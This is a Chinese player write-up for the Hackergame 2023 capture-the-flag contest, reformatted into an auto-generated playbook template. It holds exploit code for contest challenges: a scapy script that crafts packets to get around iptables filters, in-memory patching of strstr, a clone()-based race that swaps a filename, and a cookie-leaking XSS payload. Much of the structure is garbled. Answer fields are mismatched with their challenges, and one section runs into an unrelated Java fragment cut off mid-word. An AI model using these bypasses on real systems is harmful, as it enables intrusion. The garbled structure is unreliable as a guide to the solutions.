# 我的 Hackergame 2023 writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-23BD88560274F5E4`
> Repository: USTC-Hackergame/hackergame2023-writeups
> Original path: players/huige233/wp.md
> Source: https://github.com/USTC-Hackergame/hackergame2023-writeups/blob/8e142735f69af817f0ce323fac6dfc576dd8f8ef/players/huige233/wp.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

1.查询中科大图书馆管理网站可得 12 2.查询论文 可得 23 3.简单查询可得 CONFIG_TCP_CONG_BBR 4.简单查询找到论文 ECOOP

## Concept

1.查询中科大图书馆管理网站可得 12 2.查询论文 可得 23 3.简单查询可得 CONFIG_TCP_CONG_BBR 4.简单查询找到论文 ECOOP

## Objective

Reproduce the documented solution for 我的 Hackergame 2023 writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 奶奶的睡前 flag 故事
- 组委会模拟器
- 惜字如金 2.0
- 🪐 小型大语言模型星球

## Tools

python, file, git, docker

## Phases

### flag_recovery: 奶奶的睡前 flag 故事

题干中加粗字体为 谷歌的『亲儿子』 连系统都没心思升级 截图 简单检索可得漏洞 ACropalypse 使用在线网站 直接破解可得 flag

**Expected:** （以下内容由 GPT 辅助编写，如有雷同纯属巧合）

晴空万里的假期终于拍了拍翅膀飞来了。对于一心想扔掉教材、砸掉闹钟、跃向世界的 L 同学来说，期待了整整三年的跨国旅游大业终于是时候启动了，还能巧妙地顺带着做个美满的老友记。

可是，哎哟喂，他刚踩上波光粼粼的金沙海滩，那他最疼爱的华为手机就跟着海风一起去约会了大海，连他的钱包也在这场未知探索之旅中神秘失踪。

「这个地方怎么连个华为手机都不卖。若是买个苹果手机，心疼的是它连个实体 SIM 卡槽都藏起来了，回国肯定成了个大摆设。不如来个谷歌的『亲儿子』？」L 同学踌躇满志地嘀咕道。

那时，像是上天的安排，「咱这儿正好有个谷歌『亲儿子』的老手机，你拿去逍遥吧」。

L 同学满眼星光地接过，连系统都没心思升级，就开始疯狂安装那个久闻大名的 GPT 程序，甚至雀跃地在群里晒出一张跟 GPT 对话的精彩截图，一时间成为了群里的焦点人物。

### analysis: 组委会模拟器

简单尝试可知 需要点击所有消息里面带有hack[]的部分完成撤回 简单写了个js脚本 控制台打开输入即可

```js
setInterval(function() {
    var elements = document.querySelectorAll('.fakeqq-container *');
    for (var i = 0; i < elements.length; i++) {
        if (/hack\[.*\]/.test(elements[i].textContent)) {
            elements[i].click();
        }
    }
}, 300);
```

### analysis: 惜字如金 2.0

按照原则反向操作即可

```java
public class CrackSeed_Again {
	static EasyProgressBar bar = new EasyProgressBar("Seed");
	public static void main(String[] args) throws Exception {

		char[][] ctab = {"nymeh1niwemflcir}echaete".toCharArray(),
						 "a3g7}kidgojernoetlsup?he".toCharArray(),
						 "ulw!f5soadrhwnrsnstnoeqe".toCharArray(),
						 "ct{l-findiehaai{oveatase".toCharArray(),
						 "ty9kxborszstguyd?!blm-pe".toCharArray()};
		tryRecursion(4, ctab, null);

		TaskPool.Common().awaitFinish();
		System.out.println("done!");
	}
	static final int[] KEY = new int[]{53, 41, 85, 109, 75, 1, 33, 48, 77, 90,
										17, 118, 36, 25, 13, 89, 90, 3, 63, 25,
										31, 77, 27, 60, 3, 118, 24, 62, 54, 61,
										25, 63, 77, 36, 5, 32, 60, 67, 113, 28};
	private static String decrypt(char[] cod_dict) {
		int set = 0;
		CharList out = IOUtil.getSharedCharBuf();
		for (int i : KEY) {
			out.append(cod_dict[i]);
		}
		if (!out.startsWith("<REDACTED_FLAG>")) return null;
		return out.toString();
	}
	private static void tryRecursion(int depth, char[][] input_array, TextWriter out) {
		if (depth < 0) {
			bar.addCurrent(1);
			char[] outarr = new char[24*5];
			for (int i = 0; i < 5; i++) {
				System.arraycopy(input_array[i], 0, outarr, 24*i, 24);
			}
			String decrypt = decrypt(outarr);
			if (decrypt != null) {
				System.out.println(decrypt);
			}
			return;
		}

		char[] ca = input_array[depth];
		char[] tmp = new char[24];
		input_array[depth] = tmp;

		//第一原则（又称 creat 原则）：如单词最后一个字母为「e」或「E」，且该字母的上一个字母为辅音字母，则该字母予以删除。
		//第二原则（又称 referer 原则）：如单词中存在一串全部由完全相同（忽略大小写）的辅音字母组成的子串，则该子串仅保留第一个字母。
		for (int i = 0; i < ca.length; i++) {
			System.arraycopy(ca, 0, tmp, 0, i);
			tmp[i] = 'e';
			System.arraycopy(ca, i, tmp, i+1, 23-i);
			tryRecursion(depth-1, input_array, out);
		}
		for (int i = 1; i < ca.length; i++) {
			System.arraycopy(ca, 0, tmp, 0, i);
			tmp[i] = ca[i-1];
			System.arraycopy(ca, i, tmp, i+1, 23-i);
			tryRecursion(depth-1, input_array, out);
		}
	}
}
```

### analysis: 🪐 小型大语言模型星球

第一问非常简单 直接复读即可 第二问 通过以下脚本爆破 import itertools ss=tokenizer.decode([67,14396], skip_special_tokens=True) print(ss) strs = "abcdefghijklmnopqrstuvwxyz,. " #此处有一个空格 for j in range(3,7): print("range="+str(j)) for i in itertools.product(str,repeat=j): i = ''.join(i) print(i) bot(i) int i = 0; FileInputStream in = new FileInputStream("D:\\Desktop\\vedio.bin"); while(true){ i++; BufferedImage img = new BufferedImage(427,759,BufferdImage.TYPE_3BYTE_BGR); byte[] data = ((DataBufferByte) img.getRaster().g

Documented artifact:
爆破得到解 `dju`

## 🪐 流式星球

通过题目可知 从bin中可以获取到图片内容

### flag_recovery: Komm, süsser Flagge

题目中的iptables如下 第一问 识别字符串 POST 返回 rst 只需要发P 再发 OST即可 第二问同理 不过需要等待时间让iptables抛弃数据 第三问需要以下两个脚本 main.py ipoption.py 参考文档 链接

```python
from scapy.all import *
from scapy.layers.inet import IP, TCP, IPOption

import ipoption

def tcp_test(ip, port, data):
    # 第一次握手，发送SYN包
    # 请求端口和初始序列号随机生成
    p1 = IP(dst=ip,
            options=[IPOption(ipoption.streamid(b'\x00\x00\x47\x45\x54\x20\x2f\x20\x48\x54\x54\x50'))],
            ) / TCP(dport=port, sport=RandShort(), seq=RandInt(), flags='S')
    p1.show()
    print(bytes(p1))
    ans = sr1(p1, verbose=True)
    print(ans)

    # 假定此刻对方已经发来了第二次握手包：ACK+SYN

    # 对方回复的目标端口，就是我方使用的请求端口（上面随机生成的那个）
    sport = ans[TCP].dport
    s_seq = ans[TCP].ack
    d_seq = ans[TCP].seq + 1

    # 第三次握手，发送ACK确认包，顺带把数据一起带上
    print(sr1(IP(dst=ip,
                 options=[IPOption(ipoption.streamid(b'\x00\x00\x47\x45\x54\x20\x2f\x20\x48\x54\x54\x50'))],
                 ) / TCP(dport=port, sport=sport, ack=d_seq, seq=s_seq, flags='A') / data, verbose=False))

if __name__ == '__main__':
    data = 'POST / HTTP/1.1\r\n'
    data += 'Host: {target_ip}\r\n'
    data += 'User-Agent: GET / HTTP Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/90.0.4430.93 Safari/537.36\r\n'
    data += 'Content-Length: 115\r\n'
    data += 'Accept: text/html\r\n\r\n'
    data += 'youtoken\r\n'

    tcp_test("{target_ip}", 18082, data)
```

**Expected:** *filter
:INPUT ACCEPT [0:0]
:OUTPUT ACCEPT [0:0]
:FORWARD DROP [0:0]
:myTCP-1 - [0:0]
:myTCP-2 - [0:0]
:myTCP-3 - [0:0]
-A INPUT -p tcp --dport 18080 -j myTCP-1
-A INPUT -p tcp --dport 18081 -j myTCP-2
-A INPUT -p tcp --dport 18082 -j myTCP-3

-A myTCP-1 -p tcp -m string --algo bm --string "POST" -j REJECT --reject-with tcp-reset

-A myTCP-2 -p tcp -m u32 --u32 "0 >> 22 & 0x3C @ 12 >> 26 @ 0 >> 24 = 0x50" -j REJECT --reject-with tcp-reset

-A myTCP-3 -p tcp -m string --algo bm --from 0 --to 50 --string "GET / HTTP" -j ACCEPT
-A myTCP-3 -p tcp -j REJECT --reject-with tcp-reset
COMMIT

### flag_recovery: Komm, süsser Flagge (command 2)

题目中的iptables如下 第一问 识别字符串 POST 返回 rst 只需要发P 再发 OST即可 第二问同理 不过需要等待时间让iptables抛弃数据 第三问需要以下两个脚本 main.py ipoption.py 参考文档 链接

```python
from scapy.all import sr1
import ipaddress as ipa

def record_route(hop=1):
    if hop >= 10:
        raise Exception('exceed the max length of ip header')
    length = chr(hop * 4 + 3)
    option_head = b'\x07' + length.encode() + b'\x04'
    route_data = "".join(['\x00'] * 4 * hop)
    option = option_head + ('%s' % route_data).encode()
    return option

def lsrr(*source_route_table):
    hop = len(source_route_table)
    if hop >= 10:
        raise Exception('exceed the max length of ip header')
    length = chr(hop * 4 + 3)
    option_head = b'\x83' + length.encode() + b'\x04'
    option = option_head
    for ip in source_route_table:
        ip = ipa.v4_int_to_packed(int(ipa.IPv4Address(ip)))
        option = option + ip
    return option

def ssrr(*source_route_table):
    hop = len(source_route_table)
    if hop >= 10:
        raise Exception('exceed the max length of ip header')
    length = chr(hop * 4 + 3)
    option_head = b'\x89' + length.encode() + b'\x04'
    option = option_head
    for ip in source_route_table:
        ip = ipa.v4_int_to_packed(int(ipa.IPv4Address(ip)))
        option = option + ip
    return option

def timestamp(flag=0, hop=1, *specified_route):
    if flag == 0:
        if hop >= 10:
            raise Exception('exceed the max length of ip header')
        length = chr(hop * 4 + 4)
        option_head = b'\x44' + length.encode() + b'\x05\x00'
        route_data = "".join(['\x00'] * 4 * hop)
        option = option_head + ('%s' % route_data).encode()
        return option
    if flag == 1:
        if hop >= 5:
            raise Exception('exceed the max length of ip header')
        length = chr(hop * 8 + 4)
        option_head = b'\x44' + length.encode() + b'\x05\x01'
        route_data = "".join(['\x00'] * 8 * hop)
        option = option_head + ('%s' % route_data).encode()
        return option
    if flag == 3:
        hop_check = len(specified_route)
        if hop_check != hop:
            raise Exception('the number of routes is not consistent with hops')
        if hop >= 5:
            raise Exception('exceed the max length of ip header')
        length = chr(hop * 8 + 4)
        option_head = b'\x44' + length.encode() + b'\x05\x03'
        option = option_head
        for ip in specified_route:
            ip = ipa.v4_int_to_packed(int(ipa.IPv4Address(ip)))
            option = option + ip + b'\x00\x00\x00\x00'
        return option
    raise Exception('no such flag, flag must be set as 0,1,3 in timastamp option')

def streamid(byte_id):
    return b'\x88\x0E' + byte_id
```

**Expected:** *filter
:INPUT ACCEPT [0:0]
:OUTPUT ACCEPT [0:0]
:FORWARD DROP [0:0]
:myTCP-1 - [0:0]
:myTCP-2 - [0:0]
:myTCP-3 - [0:0]
-A INPUT -p tcp --dport 18080 -j myTCP-1
-A INPUT -p tcp --dport 18081 -j myTCP-2
-A INPUT -p tcp --dport 18082 -j myTCP-3

-A myTCP-1 -p tcp -m string --algo bm --string "POST" -j REJECT --reject-with tcp-reset

-A myTCP-2 -p tcp -m u32 --u32 "0 >> 22 & 0x3C @ 12 >> 26 @ 0 >> 24 = 0x50" -j REJECT --reject-with tcp-reset

-A myTCP-3 -p tcp -m string --algo bm --from 0 --to 50 --string "GET / HTTP" -j ACCEPT
-A myTCP-3 -p tcp -j REJECT --reject-with tcp-reset
COMMIT

### flag_recovery: 为什么要打开 /flag 😡

第一问 LD_PRELOAD, love! 从小问题目可知 要通过 LD_PRELOAD 劫持原本的函数让他返回正常值 第二小问 都是 seccomp 的错

```c
#include 
#include 
#include 
#include 
#include 
#include 

char* my_strstr(const char* heystack, const char* needle) {
	return NULL;
}

uint8_t my_strstr_amd64[] = {
	0xf3, 0x0f, 0x1e, 0xfa,	
	0x55,
	0x48, 0x89, 0xe5,
	0x48, 0x89, 0x7d, 0xf8,
	0x48, 0x89, 0x75, 0xf0,
	0xb8, 0x00, 0x00, 0x00, 0x00,
	0x5d,
	0xc3
};

void hook_strstr() {
	void* target = (void*)strstr;
	void* page = (void*)( ((uintptr_t)target >> 12)<< 12);
	const int page_size = 4096;
	fprintf(stderr, "strstr at %p, assume page %p\n", target, page);
	int r1 = mprotect(page, 2*page_size, PROT_READ | PROT_WRITE);
	if (r1 != 0) {
		fprintf(stderr, "mprotect(): %d\n", errno);
		return;
	}
	memcpy(target, my_strstr_amd64, sizeof(my_strstr_amd64));
	mprotect(page, 2*page_size, PROT_EXEC | PROT_WRITE);
}

int main() {
	hook_strstr();
	FILE* f = fopen("flag", "r");
	if (f == NULL) {
		printf("Cannot open file!\n");
		return 0;
	}
	char c;
	while ((c=fgetc(f)) != EOF) {
		fputc(c, stdout);
	}
	return 0;
}
```

### flag_recovery: 为什么要打开 /flag 😡 (command 2)

第一问 LD_PRELOAD, love! 从小问题目可知 要通过 LD_PRELOAD 劫持原本的函数让他返回正常值 第二小问 都是 seccomp 的错

```c
#define _GNU_SOURCE
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#include 
#define SSIZE 8192
#define BYTES 8192

char filename[] = {[0]='/', [1]='f', [2]='l', [3]='a', [4]=0, [5]=0};
char buffer[BYTES + 1];
_Alignas(16) char stack[SSIZE];

int side() {
	for(int i = 0;i < (1 << 11 | 1 << 10 | 1 << 9);i++){
		_mm_pause();
	}
	printf("Sync.");
	filename[4] = 'g';
	_mm_mfence();
	return 0;
}

int main() {
	clone(side, stack + SSIZE - 8, CLONE_SIGHAND|CLONE_FS|CLONE_VM|CLONE_FILES|CLONE_THREAD,0);
	int fd = open(filename,O_RDONLY);
	read(fd,buffer,BYTES);
	printf("%s",buffer);
	return 0;
}
```

### analysis: 微积分计算小练习 2.0

在留言页面发现，留言是直接拼接字符串得来的 所以构造"+window["name"]+" 反复执行脚本 分段拆解btoa后的cookie输出 获取到base64后的cookie 然后UrlDecode解码

Documented artifact:

    
    
    Document

    function openPage() {
        var str = ``;
        window.open('http://web/result', str);
        return 0;
    }

### analysis: 小 Z 的谜题

只写了第一问 但是这三个输入均有效

**Expected:** 010301013502013524020313020335023545123414150401154504240235240313242435243413254545450413450435

010301013502013524020313020335023545123414134504150401240235240313242435243413254545354504450415

010301013502013524020313020335023545123414150401154504240235240313242435243413254545450215452415

## Source

- Repository: `USTC-Hackergame/hackergame2023-writeups`
- Path: `players/huige233/wp.md`
- Commit: `8e142735f69af817f0ce323fac6dfc576dd8f8ef`
- URL: https://github.com/USTC-Hackergame/hackergame2023-writeups/blob/8e142735f69af817f0ce323fac6dfc576dd8f8ef/players/huige233/wp.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
